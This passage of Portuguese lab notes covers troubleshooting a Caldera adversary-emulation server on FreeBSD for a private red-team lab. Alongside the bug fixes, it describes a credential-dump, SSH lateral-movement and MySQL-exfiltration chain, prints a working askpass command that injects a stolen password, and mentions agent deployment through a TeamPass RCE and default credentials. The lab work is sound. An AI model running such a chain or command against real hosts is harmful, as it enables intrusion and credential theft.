O `/var/log/caldera.log` **não ajudou**: mtime de 08/11 (parou de registrar), apesar do processo vivo e do 500 de hoje — a exceção do save não chegou ao log. O **teste de escrita como `caldera`** foi o diagnóstico decisivo, não o log.

**Correção** (reversível, sem restart — alinha a árvore inteira de `data/` ao dono do serviço, que já é dono do resto de `/usr/local/www/caldera`):

```sh
chown -R caldera:caldera /usr/local/www/caldera/data
su -m caldera -c 'touch /usr/local/www/caldera/data/adversaries/_pt && echo OK && rm -f /usr/local/www/caldera/data/adversaries/_pt'  # → OK
```

Isso destrava **todo** o build pela UI: ability (`data/abilities/`), fact source (`data/sources/`), objective (`data/objectives/`) e adversary (`data/adversaries/`). Lição: ao instalar o port, rodar `chown -R caldera:caldera /usr/local/www/caldera/data` de uma vez, em vez de corrigir dir a dir conforme cada 500 aparece.

## 9. Cadeia completa de 8 abilities via API: o Caldera remove quebras de linha do comando NA EXECUÇÃO, não só na UI (15/11/2026)

Ao montar as 8 abilities da cadeia BSDCorp (descoberta → dump de credenciais → lateral SSH ×3 → leitura de chave → SMB anônimo → exfil MySQL) inteiramente via API (`POST /api/v2/abilities`), a primeira operação rodada ponta-a-ponta (`BSDCorp - cadeia completa`, id `97675dc0-4c31-4626-a342-b48df72434d5`) travou em dois degraus com erros que não faziam sentido para os comandos escritos:

```
# degrau 2 (dump VAmPI): comando tinha um `curl ... | awk ... | sort -u` em 2 linhas
sh: redir error

# degrau 4 (ssh lateral com askpass): comando tinha `printf` + `chmod +x` + `ssh` em 3 linhas
chmod: unrecognized option o
```

O segundo erro é o mais revelador: `chmod: unrecognized option o` só faz sentido se a linha seguinte (`SSH_ASKPASS=... ssh -o PreferredAuthentications=...`) **colou direto depois do `chmod +x "$AP"`**, sem quebra entre elas — ou seja, o shell viu `chmod +x "$AP"SSH_ASKPASS="$AP" ... ssh -o ...` como uma linha só e interpretou o primeiro `-o` que apareceu como opção do `chmod`. A ability **1** (descoberta de rede) nunca deu esse sintoma porque já tinha sido escrita como uma linha única desde o início — o que inicialmente escondeu o bug.

**Causa raiz**: o Caldera remove as quebras de linha REAIS (byte `0x0A`) do campo `command` da ability **no momento da execução pelo agente (sandcat)**, não só na renderização da textarea da UI como parecia à primeira vista. Qualquer `command` multi-linha vira, na prática, todas as linhas coladas sem separador — o que quebra silenciosamente qualquer coisa que dependa de `;`, `&&` ou uma quebra de linha real entre comandos.

**Fix**: todo `command` de ability tem que ser **uma única linha**, usando `;` (ou `&&`) como separador entre os passos, nunca uma quebra de linha real no JSON/YAML. Isso inclui comandos que já usam `printf` para gerar um script — a diferença crítica é que `printf '#!/bin/sh\necho %s\n' ...` tem um `\n` **literal de 2 caracteres** (backslash + n) dentro de uma string entre aspas, não um byte `0x0A` de verdade, então esse sobrevive normalmente dentro de uma linha só.

```sh
# QUEBRA (3 linhas reais, byte 0x0A entre elas):
AP=$(mktemp); printf '#!/bin/sh\necho %s\n' '#{bsdcorp.cred.password}' > "$AP"; chmod +x "$AP"
SSH_ASKPASS="$AP" SSH_ASKPASS_REQUIRE=force ssh -o ... ana@172.19.0.2 'echo ACESSO_FINANCEIRO; id'
RC=$?; rm -f "$AP"; exit $RC

# FUNCIONA (1 linha, mesmo comando, `;` no lugar da quebra de linha real):
AP=$(mktemp); printf '#!/bin/sh\necho %s\n' '#{bsdcorp.cred.password}' > "$AP"; chmod +x "$AP"; SSH_ASKPASS="$AP" SSH_ASKPASS_REQUIRE=force ssh -o ... ana@172.19.0.2 'echo ACESSO_FINANCEIRO; id'; RC=$?; rm -f "$AP"; exit $RC
```

**Gotcha relacionado, achado corrigindo isso**: `POST /api/v2/abilities/{id}` com um `id` que já existe **não atualiza** — a API responde erro de "already exists". Pra corrigir uma ability já criada (reescrever o `command` como single-line, por exemplo), o jeito certo é `PATCH /api/v2/abilities/{id}` (mesma lógica para `/api/v2/adversaries/{id}`).

**Prova**: depois de reescrever as abilities 2 e 3-8 como single-line via `PATCH`, uma segunda operação (`BSDCorp - cadeia completa v2`, id `4ff9e3e4-7170-4e88-9584-b1fd05c1edbe`) rodou os 8 degraus com `status: 0` em todos, incluindo saída completa (ex.: degrau 6 chegando a `uid=0(root)` via `sudo -n` no `servidor-backup`, degrau 8 trazendo as 3 linhas da tabela `clientes`). A operação v1 ficou marcada como `finished` (parcial) no histórico — não foi apagada, só substituída pela v2.

## 10. Debrief renderiza o grafo todo preto (texto sobreposto no canto) — bug real no `graph.js` do plugin, não é cosmético de UI (15/11/2026)

A página Debrief, em qualquer aba de grafo (Fact Graph, Attack Path, Steps, Tactic, Technique), renderizava um canvas inteiramente preto com um punhado de texto sobreposto no canto superior esquerdo, em vez do grafo de força espalhado. Inicialmente tratado como "cosmético" e adiado — acabou sendo um bug real no JS do plugin oficial do Caldera 5.3.0 (não algo introduzido neste lab).

**Diagnóstico**: sem acesso ao DevTools de um navegador real não dá pra confirmar qual das hipóteses (dado malformado, race de timing do Vue, exceção JS) é a causa — leitura estática do código só eliminou duas das três. Como o plugin **Claude in Chrome não está disponível nesta sessão** (ambiente headless), a saída foi automatizar um Chrome real com o `chromedriver` já instalado na máquina, falado via **WebDriver REST (W3C) puro com `urllib` do Python stdlib** — sem precisar instalar `selenium`/`playwright`:

```python
# POST /session com goog:loggingPrefs: {"browser": "ALL"} already liga a
# captura de console/exceções; POST /session/{id}/log {"type": "browser"}
# devolve tudo que foi logado desde a última chamada.
```

Login do Caldera (`admin`/`admin`, credenciais default em `conf/default.yml`) e navegação simulados via JS (`Object.getOwnPropertyDescriptor(...).set` + `dispatchEvent(new Event('input'))` para os campos — necessário pro binding reativo da Vue reconhecer o valor; `.click()` comum funciona pra botões/links). A lista de operações é um `<select multiple>` nativo — selecionar via `option.selected = true` + `dispatchEvent(new Event('change'))`.

**Causa raiz confirmada** (stack trace real, via `goog:loggingPrefs`):

```
[SEVERE] .../debrief/js/graph.js 161:20 "Fetch" TypeError: Cannot read properties of null (reading 'cloneNode')
    at cloneImgIcon (.../debrief/js/graph.js:463:52)
    at writeGraph (.../debrief/js/graph.js:234:10)
```

Em `plugins/debrief/static/js/graph.js`, `cloneImgIcon()` busca o ícone do nó por `${d.img}-img` ou, se não achar, por `${d.type}-img`; se **nenhum dos dois existir** (exatamente o caso de qualquer fact trait fora do vocabulário padrão do ATT&CK — `bsdcorp.weakpass`, `bsdcorp.cred.password`, `bsdcorp.ssh.privatekey`, `bsdcorp.db.password`, etc. — não têm ícone dedicado), cai no `catch` e tenta o fallback universal:

```js
c = document.getElementById('#unknown-img').cloneNode(true);   // BUG: '#' não pertence a getElementById
```

`getElementById` espera o id puro, não um seletor CSS — `'#unknown-img'` nunca bate com o elemento real (`id="unknown-img"`, confirmado presente no DOM: `<svg id="unknown-img">`), então `getElementById` sempre devolve `null` e `.cloneNode()` explode. Como o fallback é justamente o caminho "não sei que ícone usar", qualquer grafo com fact trait custom (ou seja, **todo** grafo desta operação) cai nele e quebra o `writeGraph()` inteiro no meio do `.each()` do D3 — o texto já inserido antes da quebra fica preso na posição inicial (canto), e a simulação de força nunca roda pro resto.

**Fix** (uma linha, aplicado como root via `su` no plugin instalado, dono/permissão restaurados depois):

```diff
- c = document.getElementById('#unknown-img').cloneNode(true);
+ c = document.getElementById('unknown-img').cloneNode(true);
```

Arquivo estático servido direto do disco a cada request — **não precisou reiniciar o Caldera** (confirmado via `curl` direto no `.js` antes/depois).

**Prova**: depois do fix, console limpo (só os 401 esperados de antes do login) e os 5 `<svg>` do Debrief (`debrief-steps-svg`, `debrief-attackpath-svg`, `debrief-tactic-svg`, `debrief-technique-svg`, `debrief-fact-svg`) somados renderizaram **44 nós com coordenadas `translate(x,y)` reais e distintas** (nenhum `NaN`, nenhum preso em (0,0)) pra operação `BSDCorp - cadeia completa v2`, incluindo os fact nodes customizados que antes quebravam tudo.

## 11. Dez/2026: no pacote `caldera-5.3.0_33` a árvore inteira veio `root:wheel`

Encontrado ao automatizar o lab para publicação (05/12/2026), numa VM nova a partir da imagem oficial `FreeBSD-15.1-RELEASE-amd64-BASIC-CLOUDINIT-zfs`. Sintomas no `/var/log/caldera.log` logo no primeiro start:

```
ERROR    Error enabling plugin=atomic, Command '['git', 'clone', '-b', 'atomic', '--depth', '1',
         'https://github.com/alonsobsd/atomic-red-team.git', 'plugins/atomic/data/atomic-red-team']'
         returned non-zero exit status 128.
ERROR    Error enabling plugin=fieldmanual, [Errno 13] Permission denied:
         '/usr/local/www/caldera/plugins/fieldmanual/sphinx-docs/_build'
```

Causa: em novembro a árvore `/usr/local/www/caldera` era do usuário do serviço (`0750 caldera:caldera`, como mostra o slide 24 da palestra); na revisão `_33` do pacote os diretórios vieram `root:wheel 0755` (os arquivos continuam `caldera:caldera 0640`). O serviço, que roda como `caldera`, não consegue criar nada fora de `data/`: o clone do Atomic Red Team falha (o que responde, com um "não", à pendência antiga sobre o plugin `atomic`), o `fieldmanual` falha e os scripts `update-agents.sh` / `update-shells.sh` não conseguem gravar os binários. A mesma revisão passou a trazer Sandcat e Manx **pré-compilados só para Windows, Linux e macOS**, sem o binário FreeBSD.

Correção: `chown -R caldera:caldera /usr/local/www/caldera && chmod 750 /usr/local/www/caldera`, e rodar os dois scripts de novo como `caldera`, como na seção 2. É o que o `provision.sh` do lab faz.

## 12. Dez/2026: a API v2 responde HTTP 500 a quase tudo (aiohttp-security 0.5)

Com o Caldera de pé ("All systems ready"), a API se comportava assim:

| Requisição | Resposta |
|---|---|
| sem chave, ou com a chave padrão `ADMIN123` | 401 (correto: a chave nova estava valendo) |
| chave nova em `config/main` ou `contacts` | 200 |
| chave nova em `health`, `agents`, `abilities`, `adversaries`, `sources`, `planners`, `operations` | **500** |
| sessão de login pela UI (`POST /enter` → 302) e depois `agents` | **500** |

O log não mostrava nada, nem com `--log DEBUG`: o `server.py` põe todos os loggers de terceiros em nível 100 (linhas 57 a 61 do 5.3.0), então o "Error handling request" do aiohttp é descartado. O traceback só apareceu rodando o `server.py` por um wrapper que mantém os loggers `aiohttp*` em DEBUG:

```
AttributeError: 'NoneType' object has no attribute 'identify'
  (app/service/auth_svc.py, get_permissions)
During handling of the above exception, another exception occurred:
ValueError: dictionary update sequence element #0 has length 1; 2 is required
  (app/api/v2/responses.py, apispec_request_validation_middleware)
```

Causa: `auth_svc.get_permissions()` busca a política de identidade com a chave de texto `'aiohttp_security_identity_policy'`. O pacote atual instala `py312-aiohttp-security 0.5.0`, que passou a guardar essa política sob um `web.AppKey` tipado (`aiohttp_security.api.IDENTITY_KEY`); a busca por texto devolve `None`. O `requirements.txt` do Caldera 5.3.0 fixa a 0.4.0, mas o port não restringe a versão. Os endpoints que respondiam 200 são justamente os que não chamam `get_permissions`.

Correção (uma linha, funciona na 0.4 e na 0.5, porque as duas exportam `IDENTITY_KEY`):

```diff
-        identity_policy = request.config_dict.get('aiohttp_security_identity_policy')
+        identity_policy = request.config_dict.get(aiohttp_security_api.IDENTITY_KEY)
```

Depois dela, os mesmos endpoints voltaram a responder 200, com o adversary `BSDCorp - cadeia completa v2`, as abilities e o fact source carregados. Vale reportar ao mantenedor do port (`security/caldera`). Na mesma revisão o pacote traz `py312-marshmallow 4.3.1`, enquanto o Caldera 5.3.0 foi escrito para o marshmallow 3; não apareceu erro ligado a isso na cadeia do lab, mas é a próxima suspeita se algo quebrar ao serializar objetos.

## 13. `service caldera start` por SSH nunca retorna

O `rc.d` do port sobe o servidor com `daemon(8)` sem a opção `-f`, então o processo herda stdin, stdout e stderr de quem chamou. Numa sessão SSH, isso segura o canal aberto: o comando remoto termina, mas o `ssh` fica esperando para sempre. Correção: `service caldera start </dev/null >/dev/null 2>&1` (idem para `restart`).

Relacionado, mas não provado: o `/var/log/caldera.log` que "parou de registrar" na seção 8.4 provavelmente é buffer. Com `daemon -o`, a saída do Python vai para um pipe e passa a ser gravada em blocos, não linha a linha; linhas recentes podem demorar a aparecer no arquivo.

## O que ainda não foi testado (pendências reais)

- Deploy efetivo de um agente a partir da UI (o one-liner gerado pela aba **Agents**) — **o deploy via RCE do TeamPass já foi confirmado (seção 6)**, com um `manx` beaconando no contato TCP; **um `sandcat` para operações baseadas em abilities também já foi subido via RCE (seção 8.2)**. Falta só o caminho pela própria UI.
- Se o plugin `atomic`, além de aparecer "Enabled" no log de start, realmente consegue clonar `alonsobsd/atomic-red-team` e gerar abilities utilizáveis.
- Acesso à interface web **de fora da VM** (só testamos via `curl 127.0.0.1` de dentro do próprio guest) — a topologia de rede (NAT vs. bridged do libvirt) e uma eventual regra de `pf` continuam sem validação real. **Parcialmente caracterizado** na seção 5: as redes libvirt do BSDCorp (`192.168.150.0/24`) e do FreeBSD (`192.168.122.0/24`) são isoladas entre si por padrão; o call-home do agente entre elas exige relay ou liberação de FORWARD. O acesso à UI de fora do guest FreeBSD em si ainda não foi testado diretamente.
- A restrição "plugin `ssl` só funciona em Linux/macOS" (já documentada em `config_caldera.md` a partir da doc oficial) não foi testada na prática nesta VM.
- ~~Rodar de fato uma operação de emulação (perfil Discovery/Hunter contra um agente)~~ — **feito (seção 8)**: perfil Discovery (12 abilities, planner `atomic`, autônomo) contra o `sandcat`, abilities com `status success` e — após o fix do `data/results/` (seção 8.3) — com saída/Facts capturados.

## Referências

- Evidência: comandos e saídas reais capturados na VM do lab (`192.168.122.215`, FreeBSD 15.1-RELEASE) em 2026-09-27 — teste próprio, sem literatura equivalente encontrada (ver `referencias.md`).
- Evidência (seção 5): medições de rede e logs reais capturados em 2026-10-26 — do host Debian BSDCorp (`192.168.150.43`), de dentro do container `teampass-web` (via `docker exec`), e do host de desenvolvimento Arch (interfaces `virbr-emp 192.168.150.1` e `virbr0 192.168.122.1`). Log de execução do `exploit.php` via `docker logs teampass-web`. Teste próprio, laboratório.
- Evidência (seção 6): deploy do agente via RCE e medições de rede/firewall capturados em 2026-10-27 — do host Arch (`ss` das conexões socat, estado dos relays, zona `libvirt` do firewalld) e **de dentro do container `teampass-web` via o próprio RCE** (`diag.php`: ICMP vs TCP vs HTTP). `GET /files/run7.php → HTTP 200 "ok"`. Download do manx pelo relay: `HTTP 200`, 6.033.592 bytes (= `manx.go-linux` da seção 2). Requisições funcionais salvas no Burp Repeater ("Caldera deploy 1-upload" e "2-trigger"). Teste próprio, laboratório.
- Evidência (seção 8): estado real dos agentes, operação e links lidos da API do Caldera FreeBSD (`192.168.122.215:8888`, sessão `red`/`admin`) em 2026-10-31; flags do sandcat lidas do checkout local `plugins/sandcat/gocat/sandcat.go`; lógica de `write_result_file`/`read_result_file`/`_save` lida em `app/service/file_svc.py`, `app/service/contact_svc.py` e `app/api/v2/managers/operation_api_manager.py`; `ls -ld data/results` (`root:wheel`), `ps` do serviço (`caldera`) e `grep "saving link" /var/log/caldera.log` (`[Errno 13]`) capturados como root via `su` na VM; fix `chown caldera:caldera data/results` aplicado e verificado (`drwxr-x--- caldera caldera`). Payload em `bsdcorp/payloads/sandcat_deploy.php`. Teste próprio, laboratório.
- [Plugin Library](https://caldera.readthedocs.io/en/latest/Plugin-library.html) — caldera.readthedocs.io — menção a `conf/local.yml` como mecanismo de override (comportamento não confirmado para `app.contact.*` nesta versão, ver acima).
- Evidência (seção 9): as duas operações completas lidas da API do Caldera FreeBSD (`192.168.122.215:8888`) em 2026-11-15 — `BSDCorp - cadeia completa` (`97675dc0-4c31-4626-a342-b48df72434d5`, parcial, comandos multi-linha) e `BSDCorp - cadeia completa v2` (`4ff9e3e4-7170-4e88-9584-b1fd05c1edbe`, 8/8 `status: 0`, comandos single-line). Abilities reescritas e comparadas via `GET`/`PATCH /api/v2/abilities/{id}`. Fonte de verdade das abilities em `bsdcorp/caldera-abilities/*.yml`. Teste próprio, laboratório.
- Evidência (seção 10): console real do navegador capturado em 2026-11-15 via `chromedriver` (WebDriver REST, `goog:loggingPrefs`) contra `192.168.122.215:8888`, sessão `admin`/`admin` (credenciais default de `conf/default.yml`). Stack trace do `TypeError` e `grep -n unknown-img plugins/debrief/static/js/graph.js` (antes/depois) capturados como root via `su` na VM. Patch aplicado em `graph.js:463`, dono/permissão (`caldera:caldera`, `640`) restaurados. Verificação pós-fix: 44 nós com `transform` real nos 5 SVGs do Debrief para a operação `4ff9e3e4`. Teste próprio, laboratório.
- Código-fonte instalado localmente: `/usr/local/www/caldera/server.py`, `/usr/local/www/caldera/app/service/event_svc.py`, `/usr/local/www/caldera/conf/default.yml`, `/usr/local/www/caldera/plugins/manx/update-shells.sh`, `/usr/local/www/caldera/plugins/sandcat/update-agents.sh` — parte do pacote `caldera-5.3.0_25` (`security/caldera`, FreeBSD-ports).
